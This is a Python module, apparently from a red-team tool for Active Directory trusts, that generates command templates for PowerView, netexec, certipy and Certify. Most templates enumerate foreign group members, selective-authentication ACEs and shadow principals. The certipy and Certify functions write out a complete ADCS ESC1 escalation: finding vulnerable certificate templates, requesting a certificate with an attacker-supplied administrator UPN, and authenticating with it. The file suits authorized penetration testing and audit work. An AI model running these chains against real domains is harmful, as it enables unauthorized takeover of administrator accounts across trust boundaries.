"""PowerView, netexec, certipy, and other tool command templates."""

from __future__ import annotations

from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from trustcrawler.analyser.models import Trust


def foreign_membership_powerview(trust: Trust) -> list[dict]:
    """Foreign group membership via PowerView (Windows)."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate foreign group members in {target}",
            "command": (
                f"# Import PowerView\n"
                f"Import-Module PowerView.ps1\n"
                f"\n"
                f"# Find foreign group members\n"
                f"Get-DomainForeignGroupMember -Domain {target}\n"
                f"\n"
                f"# Resolve SIDs to names\n"
                f"Get-DomainForeignGroupMember -Domain {target} | "
                f"% {{ Convert-SidToName $_.MemberName }}"
            ),
        },
    ]


def foreign_membership_netexec(trust: Trust) -> list[dict]:
    """Foreign group membership via netexec (Linux)."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate groups in {target} with netexec",
            "command": (
                f"netexec ldap <TARGET-DC-IP> -u USER -p PASSWORD"
                f" -d {source}"
                f" --groups"
            ),
            "notes": [
                "Cross-domain enumeration may require explicit target DC IP.",
            ],
        },
    ]


def cross_adcs_certipy(trust: Trust) -> list[dict]:
    """Cross-trust ADCS enumeration via certipy (Linux)."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Find vulnerable templates in {target}",
            "command": (
                f"certipy find -u 'USER@{source}' -p 'PASSWORD'"
                f" -dc-ip <TARGET-DC-IP> -vulnerable -stdout"
            ),
            "notes": [
                "Cross-forest enrollment needs templates that permit foreign principals.",
                "Focus on ESC1 (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT + client auth).",
            ],
        },
        {
            "step": 2,
            "title": "Request certificate with attacker-supplied SAN",
            "prereq": "Vulnerable ESC1 template found",
            "command": (
                f"certipy req -u 'USER@{source}' -p 'PASSWORD'"
                f" -dc-ip <TARGET-DC-IP>"
                f" -ca '<CA-NAME>' -template '<VULN-TEMPLATE>'"
                f" -upn 'administrator@{target}'"
            ),
        },
        {
            "step": 3,
            "title": "Authenticate with obtained certificate",
            "command": (
                f"certipy auth -pfx administrator.pfx"
                f" -dc-ip <TARGET-DC-IP>"
                f" -domain {target}"
            ),
        },
    ]


def cross_adcs_certify(trust: Trust) -> list[dict]:
    """Cross-trust ADCS enumeration via Certify (Windows)."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Find vulnerable templates in {target}",
            "command": (
                f"Certify.exe find /vulnerable /domain:{target}"
            ),
        },
        {
            "step": 2,
            "title": "Request certificate from vulnerable template",
            "prereq": "Vulnerable template identified",
            "command": (
                f"Certify.exe request /ca:<CA-NAME>"
                f" /template:<VULN-TEMPLATE>"
                f" /altname:administrator@{target}"
            ),
        },
    ]


def selective_auth_enum(trust: Trust) -> list[dict]:
    """Enumerate selective authentication ACEs."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": "Find computers with Allowed-To-Authenticate",
            "command": (
                f"# PowerView (Windows):\n"
                f"Get-DomainComputer -Domain {target} | "
                f"Get-DomainObjectAcl -ResolveGUIDs | "
                f"? {{$_.ActiveDirectoryRights -match 'ExtendedRight' -and "
                f"$_.ObjectAceType -match 'Allowed-To-Authenticate'}}\n"
                f"\n"
                f"# Or search LDAP for the extended right GUID:\n"
                f"# 68B1D179-0D15-4D4F-AB71-46152E79A7BC"
            ),
            "notes": [
                "When selective auth is enabled, you can only access computers "
                "where your foreign principal has Allowed-To-Authenticate.",
            ],
        },
    ]


def shadow_principals(trust: Trust) -> list[dict]:
    """Shadow principal enumeration for PAM trusts (Windows)."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": "Enumerate shadow principals",
            "command": (
                f"# PowerView:\n"
                f"Get-ADObject -SearchBase 'CN=Shadow Principal Configuration,"
                f"CN=Services,CN=Configuration,DC={',DC='.join(target.split('.'))}'"
                f" -Filter * -Properties *\n"
                f"\n"
                f"# Check msDS-ShadowPrincipalSid for target group mappings\n"
                f"# Check member attribute for bastion forest users"
            ),
        },
    ]


OTHER_COMMANDS = {
    "foreign_membership_powerview": foreign_membership_powerview,
    "foreign_membership_netexec": foreign_membership_netexec,
    "cross_adcs_certipy": cross_adcs_certipy,
    "cross_adcs_certify": cross_adcs_certify,
    "selective_auth_enum": selective_auth_enum,
    "shadow_principals": shadow_principals,
}
